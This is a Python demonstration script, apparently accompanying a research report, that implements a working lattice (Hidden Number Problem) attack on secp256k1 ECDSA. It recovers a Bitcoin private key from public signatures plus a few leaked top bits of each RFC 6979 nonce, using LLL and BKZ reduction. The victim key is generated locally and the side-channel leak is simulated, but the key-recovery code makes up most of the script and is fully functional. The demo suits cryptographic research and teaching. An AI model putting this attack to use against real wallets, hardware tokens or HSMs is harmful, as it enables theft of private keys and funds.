#!/usr/bin/env python3
"""
Demo 5: Attacking a REAL secp256k1 wallet key via leaked nonce bits
===================================================================

Companion to "Attacking ECDSA with Leaky Nonces" (Demos 1-4). Demos 1-3 ran at
toy scale (n=547, 2^48, 2^16) and only *extrapolated* to Bitcoin. This demo runs
the Hidden Number Problem lattice attack on the actual secp256k1 curve, against a
genuine Bitcoin private key, a genuine Bitcoin address, and nonces produced by the
real wallet nonce algorithm (RFC 6979 / HMAC-DRBG, as used by libsecp256k1).

THREAT MODEL (the realistic one - Minerva / TPM-FAIL / LadderLeak, 2020)
-----------------------------------------------------------------------
The wallet's nonce generation is CORRECT and unbiased: full-range RFC 6979.
The leak is NOT a broken RNG. It is a microarchitectural side channel - the
running time of the scalar multiplication k*G depends on the bit-length of k, so
an attacker co-located on the machine (or measuring a hardware token / HSM / TPM)
learns the top few bits of each otherwise-perfect nonce. Published signatures plus
those leaked top bits are enough to reconstruct the full 256-bit private key.

This is distinct from the report's Demo 4 (broken/faulted deterministic nonces):
here the deterministic nonce is working exactly as designed, and the key still
falls out once the hardware leaks a handful of bits per signature.

Dependency: fpylll (pip install fpylll) for LLL/BKZ. Everything else is stdlib.
Exact rational LLL "from scratch" (as in Demos 1-3) is impractical at 256 bits /
dimension ~40-130, so we use the standard lattice-reduction library here, which is
what every published HNP/ECDSA tool (incl. the Minerva artifact) uses.
"""

import hmac, hashlib, random, time
from fpylll import IntegerMatrix, LLL, BKZ

# ----------------------------------------------------------------------------
# secp256k1
# ----------------------------------------------------------------------------
P  = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
A, B_CURVE = 0, 7
Gx = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
Gy = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
N  = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141  # group order

def inv(x, m): return pow(x, -1, m)

def padd(Pt, Qt):
    if Pt is None: return Qt
    if Qt is None: return Pt
    x1, y1 = Pt; x2, y2 = Qt
    if x1 == x2 and (y1 + y2) % P == 0: return None
    l = (3*x1*x1) * inv(2*y1, P) % P if Pt == Qt else (y2 - y1) * inv((x2 - x1) % P, P) % P
    x3 = (l*l - x1 - x2) % P
    return (x3, (l*(x1 - x3) - y1) % P)

def pmul(k, Pt):
    R = None; Q = Pt
    while k > 0:
        if k & 1: R = padd(R, Q)
        Q = padd(Q, Q); k >>= 1
    return R

G = (Gx, Gy)

# ----------------------------------------------------------------------------
# Bitcoin address + WIF encoding (so the recovered secret is visibly a real key)
# ----------------------------------------------------------------------------
_B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
def b58check(payload: bytes) -> str:
    chk = hashlib.sha256(hashlib.sha256(payload).digest()).digest()[:4]
    n = int.from_bytes(payload + chk, "big"); out = ""
    while n > 0: n, r = divmod(n, 58); out = _B58[r] + out
    return "1" * (len(payload + chk) - len((payload + chk).lstrip(b"\x00"))) + out

def wif(priv: int) -> str:                      # mainnet compressed WIF
    return b58check(b"\x80" + priv.to_bytes(32, "big") + b"\x01")

def compressed_pubkey(Q) -> bytes:
    x, y = Q
    return (b"\x02" if y % 2 == 0 else b"\x03") + x.to_bytes(32, "big")

def hash160(b: bytes) -> bytes:
    return hashlib.new("ripemd160", hashlib.sha256(b).digest()).digest()

_CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
def _bech32_polymod(values):
    GEN = [0x3b6a57b2, 0x26508e6d, 0x1ea119fa, 0x3d4233dd, 0x2a1462b3]; chk = 1
    for v in values:
        b = chk >> 25; chk = (chk & 0x1ffffff) << 5 ^ v
        for i in range(5):
            chk ^= GEN[i] if (b >> i) & 1 else 0
    return chk
def _hrp_expand(hrp): return [ord(c) >> 5 for c in hrp] + [0] + [ord(c) & 31 for c in hrp]
def _convertbits(data, frm, to, pad=True):
    acc = 0; bits = 0; ret = []; maxv = (1 << to) - 1
    for b in data:
        acc = (acc << frm) | b; bits += frm
        while bits >= to: bits -= to; ret.append((acc >> bits) & maxv)
    if pad and bits: ret.append((acc << (to - bits)) & maxv)
    return ret
def p2wpkh_address(Q, hrp="bc") -> str:          # native SegWit v0 (bc1...)
    prog = hash160(compressed_pubkey(Q))
    data = [0] + _convertbits(prog, 8, 5)
    chk = _bech32_polymod(_hrp_expand(hrp) + data + [0]*6) ^ 1
    checksum = [(chk >> 5*(5-i)) & 31 for i in range(6)]
    return hrp + "1" + "".join(_CHARSET[d] for d in data + checksum)

# ----------------------------------------------------------------------------
# RFC 6979 deterministic nonce (exactly what a Bitcoin wallet generates)
# ----------------------------------------------------------------------------
def rfc6979_nonce(priv: int, z: int) -> int:
    xo = priv.to_bytes(32, "big")
    zo = (z % N).to_bytes(32, "big")            # bits2octets(h1) for a 256-bit order
    V = b"\x01" * 32; K = b"\x00" * 32
    K = hmac.new(K, V + b"\x00" + xo + zo, hashlib.sha256).digest(); V = hmac.new(K, V, hashlib.sha256).digest()
    K = hmac.new(K, V + b"\x01" + xo + zo, hashlib.sha256).digest(); V = hmac.new(K, V, hashlib.sha256).digest()
    while True:
        V = hmac.new(K, V, hashlib.sha256).digest()
        k = int.from_bytes(V, "big")
        if 1 <= k < N: return k
        K = hmac.new(K, V + b"\x00", hashlib.sha256).digest(); V = hmac.new(K, V, hashlib.sha256).digest()

def sign(priv: int, z: int):
    k = rfc6979_nonce(priv, z)
    r = pmul(k, G)[0] % N
    s = inv(k, N) * (z + r * priv) % N
    if s > N // 2: s = N - s                     # low-S (BIP 62 / Bitcoin policy)
    return r, s

# ----------------------------------------------------------------------------
# The attack: Hidden Number Problem via lattice reduction
# ----------------------------------------------------------------------------
def leaky_sign(priv, z, ell):
    """Produce a real signature and the side-channel leak: the top `ell` bits of
    the signature-consistent nonce. (We compute the effective nonce from the
    published low-S signature; for non-negated signatures it is the real RFC 6979
    nonce. A timing channel leaks the scalar's bit-length - we model it at the
    nonce level so the HNP bookkeeping is exact and transparent.)"""
    r, s = sign(priv, z)
    k_eff = inv(s, N) * (z + r * priv) % N       # nonce consistent with (r,s,z)
    top_bits = k_eff >> (256 - ell)              # <- the only thing the attacker learns about k
    return r, s, top_bits

def recover_key(pub, sigs, leaks, zs, ell, bkz_betas=()):
    """sigs=[(r,s)], leaks=[top_bits], zs=[z]. Returns recovered priv or None."""
    m = len(sigs)
    w = 256 - ell; Bnd = 1 << w                   # unknown low part of each nonce < Bnd
    t = []; u = []
    for (r, s), a, z in zip(sigs, leaks, zs):
        t.append(r * inv(s, N) % N)
        u.append((z * inv(s, N) - a * Bnd) % N)   # fold in the known top bits
    # d-eliminated, centered HNP lattice (dimension m+1). Reference = signature 0.
    t0i = inv(t[0], N)
    alpha = [t[i] * t0i % N for i in range(m)]     # k_i - alpha_i*k_0 == beta_i (mod N)
    beta  = [(u[i] - alpha[i] * u[0]) % N for i in range(m)]
    dim = m + 1
    M = IntegerMatrix(dim, dim)
    M[0, 0] = 1
    for i in range(1, m): M[0, i] = alpha[i]
    for i in range(1, m): M[i, i] = N
    M[m, 0] = -(Bnd // 2)                          # center k_0 to [-B/2, B/2)
    for i in range(1, m): M[m, i] = beta[i] - Bnd // 2
    M[m, m] = Bnd
    LLL.reduction(M)
    def scan():
        for i in range(dim):
            row = [M[i, j] for j in range(dim)]
            for sg in (1, -1):
                k0 = sg * row[0] + Bnd // 2        # undo centering
                if 0 <= k0 < Bnd:
                    d = (k0 - u[0]) * t0i % N      # k_0 = u_0 + t_0*d  =>  d
                    if pmul(d, G) == pub: return d
        return None
    d = scan()
    if d is not None: return d
    for bs in bkz_betas:                           # escalate to BKZ for tighter leaks
        BKZ.reduction(M, BKZ.Param(block_size=bs, max_loops=10))
        d = scan()
        if d is not None: return d
    return None

# ----------------------------------------------------------------------------
def run(scenario, priv, pub, ell, m, bkz_betas=(), seed=0):
    random.seed(seed)
    zs = [int.from_bytes(hashlib.sha256(f"tx-{scenario}-{i}".encode()).digest(), "big") % N
          for i in range(m)]
    sigs = []; leaks = []
    for z in zs:
        r, s, a = leaky_sign(priv, z, ell)
        sigs.append((r, s)); leaks.append(a)
    t0 = time.time()
    rec = recover_key(pub, sigs, leaks, zs, ell, bkz_betas)
    dt = time.time() - t0
    print(f"  [{scenario}] {ell}-bit leak/sig, {m} signatures, "
          f"lattice dim {m+1}  ->  {dt:5.1f}s")
    if rec == priv:
        print(f"           RECOVERED private key: {hex(rec)}")
        print(f"           recovered WIF == wallet WIF: {wif(rec) == wif(priv)}")
    else:
        print(f"           not recovered (need more signatures or larger BKZ block)")
    return rec == priv

def main():
    random.seed(0xB17C01)
    priv = random.randrange(1, N)                  # a realistic 256-bit wallet key
    pub = pmul(priv, G)
    print("=" * 70)
    print("A real secp256k1 Bitcoin wallet")
    print("=" * 70)
    print(f"  private key (WIF) : {wif(priv)}")
    print(f"  private key (hex) : {hex(priv)}")
    print(f"  compressed pubkey : {compressed_pubkey(pub).hex()}")
    print(f"  P2PKH  address    : {b58check(bytes([0]) + hash160(compressed_pubkey(pub)))}")
    print(f"  P2WPKH address    : {p2wpkh_address(pub)}")
    print(f"  nonces            : RFC 6979 (HMAC-SHA256 DRBG), low-S, as libsecp256k1\n")
    print("Attacker sees public signatures + a side-channel leak of each nonce's top bits.\n")

    print("Scenario A - generous 8-bit leak (plain LLL, the clean demonstration):")
    okA = run("A", priv, pub, ell=8, m=40, seed=1)
    print("\nScenario B - tighter 5-bit leak (needs BKZ; the sub-byte regime the")
    print("            report flags as the hard frontier at 256 bits):")
    okB = run("B", priv, pub, ell=5, m=70, bkz_betas=(20, 30), seed=2)

    print("\n" + "=" * 70)
    print(f"Result: 8-bit leak {'BROKEN' if okA else 'failed'}; "
          f"5-bit leak {'BROKEN' if okB else 'failed'}.")
    print("A wallet with flawless RFC 6979 nonces still loses its key when the")
    print("hardware leaks a few bits per signature. This is the HNP lattice attack")
    print("of Demos 1-2, run at full production scale on a genuine Bitcoin key.")
    print("=" * 70)

if __name__ == "__main__":
    main()
